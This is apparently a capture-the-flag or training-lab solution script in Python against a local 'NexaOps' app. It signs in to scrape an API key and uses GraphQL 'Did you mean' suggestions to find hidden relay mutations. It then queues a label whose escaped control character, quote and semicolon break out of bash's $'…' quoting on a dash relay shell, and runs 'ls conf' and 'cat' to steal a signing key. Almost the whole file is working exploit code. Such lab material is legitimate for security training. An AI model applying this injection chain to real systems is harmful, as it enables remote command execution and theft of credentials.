#!/usr/bin/env python3
"""Lab 61 solution: a relay task quoted for the wrong shell.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, reads a relay id from the Automation API, lets the
fleet gateway's field suggestions name its relay mutations, confirms that the relay's shell does not understand
bash's $'…' quoting, and queues labels whose decoded control character and quote break out of that quoting when the
queue is flushed. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
# \001 is a control character, so bash's printf %q writes $'…'; \047 is ' and \073 is ;, written as escapes
# because the label may not contain ; as typed.
BREAKOUT = r"\001\047\073{command}\073#"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, body: bytes | None = None):
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if body is not None:
        request.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    def fleet(query: str, variables: dict | None = None) -> dict:
        body = json.dumps({"query": query, "variables": variables or {}}).encode()
        status, raw = call("POST", f"{base}/graphql/fleet", key, body)
        if status != 200:
            fail(f"/graphql/fleet answered {status}: {raw.decode(errors='replace')}")
        return json.loads(raw)

    # 1. Automation API: the relays and their ids (rotated on every reset).
    status, raw = call("GET", f"{base}/api/v2/fleet/relay", key)
    if status != 200:
        fail(f"listing relays failed: {status}")
    relay = json.loads(raw)["relays"][0]["relayId"]
    print(f"[+] relay {relay}")

    # 2. The way in: introspection is off, but a near-miss mutation name gets "Did you mean …?".
    def suggested(guess: str) -> str:
        message = fleet("mutation { %s }" % guess)["errors"][0]["message"]
        match = re.search(r"Did you mean '(\w+)'", message)
        if not match:
            fail(f"no suggestion for {guess}: {message}")
        return match.group(1)

    queue, flush = suggested("queueRelay"), suggested("flushQueue")
    print(f"[+] fleet mutations: {queue}, {flush}")

    def run(label: str) -> list[str]:
        # 3. Queue the label (stored, quoted by bash), 4. flush the queue (run by the relay's /bin/sh).
        queued = fleet("mutation($r: ID!, $l: String!) { %s(relayId: $r, label: $l) { taskId command } }" % queue,
                       {"r": relay, "l": label})
        if queued.get("errors"):
            fail(f"{queue} refused: {queued['errors'][0]['message']}")
        print(f"[+] queued: {queued['data'][queue]['command']}")
        flushed = fleet("mutation($r: ID!) { %s(relayId: $r) { ran output } }" % flush, {"r": relay})
        if flushed.get("errors"):
            fail(f"{flush} refused: {flushed['errors'][0]['message']}")
        return flushed["data"][flush]["output"]

    # Fingerprint: a tab makes bash write $'probe\tA'; a shell without ANSI-C quoting forwards "$probe\tA".
    probe = run(r"probe\tA")
    if not any('"$probe\\tA"' in line for line in probe):
        fail(f"the relay's shell reads $'…' quoting: {probe}")
    print("[+] the relay's shell forwards $'…' literally: it is not bash (dash)")

    listing = [line.strip() for line in run(BREAKOUT.format(command="ls conf")) if re.fullmatch(r"[\w.-]+", line.strip())]
    print(f"[+] conf holds: {' '.join(listing)}")
    key_file = next((name for name in listing if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")
    output = [line.strip() for line in run(BREAKOUT.format(command=f"cat conf/{key_file}"))]
    secret = next((line for line in output if re.fullmatch(r"rsk-[0-9a-f]{24}", line)), None)
    if secret is None:
        fail(f"the key was not in the flush output: {output}")
    print(f"[+] relay signing key: {secret}")


if __name__ == "__main__":
    main()
